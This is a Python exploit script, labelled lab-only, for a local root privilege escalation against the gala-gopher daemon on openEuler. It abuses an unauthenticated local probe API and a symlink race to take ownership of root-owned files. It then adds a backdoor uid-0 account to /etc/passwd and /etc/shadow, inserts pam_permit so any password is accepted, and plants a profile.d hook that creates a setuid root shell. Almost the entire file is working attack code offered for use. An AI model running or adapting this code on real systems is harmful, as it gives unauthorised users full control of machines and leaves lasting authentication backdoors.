#!/usr/bin/env python3
"""
runsploit — GALA-GOPHER-001 full chain (unprivileged -> uid 0). LAB USE ONLY.

Runs as an UNPRIVILEGED user. No root steps anywhere:
  stage A: chown /etc/passwd to us via gala-gopher java-attach symlink (userns bypass)
           -> rewrite with `sick` uid-0 account (password in /etc/shadow, stage B)
  stage B: chown /etc/shadow to us -> append properly hashed `sick` entry
Trigger is the unauthenticated probe-config API on 127.0.0.1:9999 (any local user).

Fully self-contained: probes the environment and arms the jvm probe itself.
Usage: ./afflicted.sh                drop into an interactive root shell (default)
       ./afflicted.sh pwn     create uid-0 account (sick/meow) in passwd+shadow
       ./afflicted.sh backdoor  PAM permit (any user / any password)
"""
import os, sys, time, json, subprocess, urllib.request, urllib.parse

API = "http://127.0.0.1:9999/jvm"
EXT_DIR = "/opt/gala-gopher/extend_probes"
HOME = os.path.expanduser("~")
INNER = os.path.join(HOME, ".rs_inner.py")
TOGGLE = os.path.join(HOME, ".rs_toggle")
AGENT_CANDIDATES = ["JvmProbeAgent1_0.jar", "JvmProbeAgent.jar"]
AGENTS = []   # refined by preflight()()
USER, PASSWORD = "sick", "meow"
BANNER = r"""
 _._     _,-'""`-._
(,-.`._,'(       |\`-/|
    `-.-' \ )-`( , o o)
          `-    \`_`"'-
      _SiCk // afflicted.sh
"""

INNER_SRC = '''
import ctypes, socket, time
ctypes.CDLL(None, use_errno=True).prctl(15, b"java", 0, 0, 0)
while True:
    try:
        s = socket.create_connection(("127.0.0.1", 8888), timeout=2); s.close()
    except Exception:
        pass
    time.sleep(1)
'''

def die(msg):
    print("[-] " + msg); sys.exit(1)

def banner():
    print(BANNER)

def put_probe(variant):
    snooper = ([{"comm": "java", "cmdline": ""}] if variant == 0 else
               [{"comm": "java", "cmdline": ""}, {"comm": "javaX", "cmdline": ""}])
    body = {"cmd": {"probe": []}, "snoopers": {"proc_name": snooper}, "state": "running"}
    data = ("json=" + json.dumps(body)).encode()
    req = urllib.request.Request(API, data=data, method="PUT")
    try:
        with urllib.request.urlopen(req, timeout=8) as r:
            return r.read().decode().strip()
    except urllib.error.HTTPError as e:
        return "HTTP%d: %s" % (e.code, e.read().decode().strip()[:120])
    except urllib.error.URLError as e:
        return "CONN: %s" % e

def spawn_attacker(target):
    with open(INNER, "w") as f:
        f.write(INNER_SRC)
    links = " && ".join("ln -sf %s /tmp/%s" % (target, n) for n in AGENTS)
    cmd = f"mount -t tmpfs -o mode=755 tmpfs /tmp && {links} && exec python3 {INNER}"
    return subprocess.Popen(["unshare", "-Ur", "-m", "bash", "-c", cmd],
                            start_new_session=True,
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

def put_state(state):
    body = {"cmd": {"probe": []}, "snoopers": {"proc_name": [{"comm": "java", "cmdline": ""}]},
            "state": state}
    data = ("json=" + json.dumps(body)).encode()
    req = urllib.request.Request(API, data=data, method="PUT")
    try:
        with urllib.request.urlopen(req, timeout=8) as r:
            return r.read().decode().strip()
    except urllib.error.HTTPError as e:
        return "HTTP%d: %s" % (e.code, e.read().decode().strip()[:120])

def detect_agents():
    """Which agent jar will the daemon plant? Glob if perms allow, else bait all."""
    import glob
    try:
        hits = sorted(glob.glob(EXT_DIR + "/JvmProbeAgent*.jar"))
        if hits:
            return [os.path.basename(h) for h in hits]
    except Exception:
        pass
    return AGENT_CANDIDATES

def probe_running():
    return subprocess.run(["pgrep", "-x", "jvmprobe"],
                          stdout=subprocess.DEVNULL).returncode == 0

def preflight():
    """Self-contained recon + arming. No admin help required."""
    global AGENTS
    AGENTS = detect_agents()
    print("[*] checking target")
    r = put_state("running")            # arm the jvm probe via the unauth API
    if r.startswith("CONN"):
        die("gala-gopher REST API unreachable - daemon not running?")
    if r.startswith("HTTP"):
        die("probe-config API rejected: %s" % r)
    for _ in range(10):
        if probe_running():
            break
        time.sleep(1)
    if not probe_running():
        restart_probe()
        time.sleep(3)
    if not probe_running():
        die("jvmprobe did not start (api said: %s)" % r)
    print("[+] api up, probe armed, bait: %s" % ", ".join(AGENTS))

def restart_probe():
    put_state("stopped")
    time.sleep(1)
    return put_state("running")

def wait_owner(path, uid, timeout, variant):
    restart_probe()                         # fresh config push at probe start
    put_probe(variant)                      # snooper CHANGE forces re-scan+re-push
    deadline = time.time() + timeout
    poked = time.time()
    while time.time() < deadline:
        try:
            if os.stat(path).st_uid == uid:
                return True
        except FileNotFoundError:
            pass
        if time.time() - poked > 12:        # keep alternating the snooper content
            variant = 1 - variant
            put_probe(variant)
            restart_probe()
            poked = time.time()
        time.sleep(1)
    return False

def sha512_crypt(pw):
    return subprocess.check_output(["openssl", "passwd", "-6", pw]).decode().strip()

PAM_FILES = ["/etc/pam.d/system-auth", "/etc/pam.d/password-auth"]
PAM_LINE = "auth\tsufficient\tpam_permit.so\t# gala-gopher-001\n"

def pam_backdoor():
    """Flip both PAM stacks to us, prepend pam_permit -> any password works everywhere."""
    for f in PAM_FILES:
        real = os.path.realpath(f)
        print("[*] %s" % real)
        stash = os.path.join(HOME, os.path.basename(f) + ".stash")
        if os.stat(real).st_uid != me_uid():
            subprocess.run(["cp", real, stash], check=True)
            a = spawn_attacker(real)
            if not wait_owner(real, me_uid(), 45, 0):
                a.terminate(); die("no flip on %s" % real)
            a.terminate(); time.sleep(1)
        else:
            if not os.path.exists(stash):
                subprocess.run(["cp", real, stash], check=True)
        os.chmod(real, 0o644)
        body = open(stash).read()
        if PAM_LINE not in body:
            open(real, "w").write(PAM_LINE + body)
        print("[+] pam_permit in %s" % os.path.basename(real))
    print("[+] any user / any password")

PROFILE_DROP = "/etc/profile.d/sm3sum.sh"   # existing root-owned script: overwrite-in-place
ROOTSHELL = "/var/tmp/.gala"   # /tmp is nosuid on openEuler
DROP_SRC = ("#!/bin/sh\n"
            "# (sourced by every login shell: never exit/return here)\n"
            "if [ \"$(id -u)\" = 0 ]; then ( cp -f /bin/bash " + ROOTSHELL +
            "; chown root:root " + ROOTSHELL + "; chmod 4755 " + ROOTSHELL +
            " ) >/dev/null 2>&1 & fi\n")

def drop_shell():
    """Root-owned setuid shell via /etc/profile.d (no owner check on sourcing).
    Chains the PAM stage for a deterministic root login trigger."""
    import pty
    if os.path.exists(ROOTSHELL) and os.stat(ROOTSHELL).st_uid == 0:
        print("[!] rootshell present, re-running")
    pam_backdoor()                       # any-password root ssh (idempotent)
    print("[*] %s" % PROFILE_DROP)
    stash = os.path.join(HOME, "sm3sum.stash")
    if not os.path.exists(stash):
        subprocess.run(["cp", PROFILE_DROP, stash], check=True)
    owned = os.path.exists(PROFILE_DROP) and os.stat(PROFILE_DROP).st_uid == me_uid()
    if not owned:
        a = spawn_attacker(PROFILE_DROP) # dangling symlink -> daemon creates it, chowns to us
        if not wait_owner(PROFILE_DROP, me_uid(), 45, 0):
            a.terminate(); die("no flip on %s" % PROFILE_DROP)
        a.terminate(); time.sleep(1)
    open(PROFILE_DROP, "w").write(DROP_SRC)
    os.chmod(PROFILE_DROP, 0o644)
    print("[*] waiting on root login")
    pid, fd = pty.fork()
    if pid == 0:
        os.execvp("ssh", ["ssh", "-o", "StrictHostKeyChecking=no",
                          "root@127.0.0.1", "bash -l -c true"])
    seen = b""
    while True:
        try:
            data = os.read(fd, 4096)
        except OSError:
            break
        if not data:
            break
        seen += data
        if b"assword" in seen:
            os.write(fd, b"any-password-will-do\n")
            seen = b""
    os.waitpid(pid, 0)
    for _ in range(10):
        if os.path.exists(ROOTSHELL):
            break
        time.sleep(1)
    try:
        st = os.stat(ROOTSHELL)
        print("[+] %s uid=%d %o" % (ROOTSHELL, st.st_uid, st.st_mode & 0o7777))
        if st.st_uid == 0 and (st.st_mode & 0o4000):
            print("[+] shell ready")
            os.execv(ROOTSHELL, [ROOTSHELL, "-p"])   # replace self: interactive euid=0
        else:
            die("rootshell not setuid")
    except FileNotFoundError:
        die("drop never fired")

def me_uid():
    return os.getuid()

def main():
    if os.geteuid() == 0:
        die("run as an unprivileged user, not root")
    banner()
    mode = sys.argv[1] if len(sys.argv) > 1 else "shell"
    if mode not in ("pwn", "backdoor", "shell"):
        die("usage: exploit [pwn|backdoor]   (no args = root shell)")
    me = os.getuid()
    variant = 0
    if os.path.exists(TOGGLE):
        variant = 1 - int(open(TOGGLE).read().strip() or 0)
    open(TOGGLE, "w").write(str(variant))

    preflight()
    if mode == "shell":
        drop_shell()
        return
    if mode == "backdoor":
        pam_backdoor()
        return

    h = sha512_crypt(PASSWORD)
    days = int(time.time() // 86400)

    # ---- stage A: /etc/passwd ----
    print("[*] /etc/passwd")
    if os.stat("/etc/passwd").st_uid == me:
        print("[!] passwd already ours")
        stash = os.path.join(HOME, "passwd.stash")
        if not os.path.exists(stash):
            subprocess.run(["cp", "/etc/passwd", stash], check=True)
    else:
        subprocess.run(["cp", "/etc/passwd", os.path.join(HOME, "passwd.stash")], check=True)
        a = spawn_attacker("/etc/passwd")
        if not wait_owner("/etc/passwd", me, 45, variant):
            a.terminate(); die("no flip on /etc/passwd")
        a.terminate(); time.sleep(1)
    open("/etc/passwd", "w").write(
        open(os.path.join(HOME, "passwd.stash")).read().rstrip("\n")
        + f"\n{USER}:x:0:0:pwned by gala-gopher:/root:/bin/bash\n")
    print("[+] %s uid-0 in passwd" % USER)

    # ---- stage B: /etc/shadow ----
    print("[*] /etc/shadow")
    if os.stat("/etc/shadow").st_uid != me:
        b = spawn_attacker("/etc/shadow")
        if not wait_owner("/etc/shadow", me, 45, 1 - variant):
            b.terminate(); die("no flip on /etc/shadow")
        b.terminate(); time.sleep(1)
    os.chmod("/etc/shadow", 0o600)
    shadow = open("/etc/shadow").read().rstrip("\n")
    shadow = "\n".join(l for l in shadow.splitlines() if not l.startswith(USER + ":"))
    open("/etc/shadow", "w").write(f"{shadow}\n{USER}:{h}:{days}:0:99999:7:::\n")
    print("[+] %s hash in shadow" % USER)
    print("[+] done: ssh %s@<host> / %s" % (USER, PASSWORD))

if __name__ == "__main__":
    main()
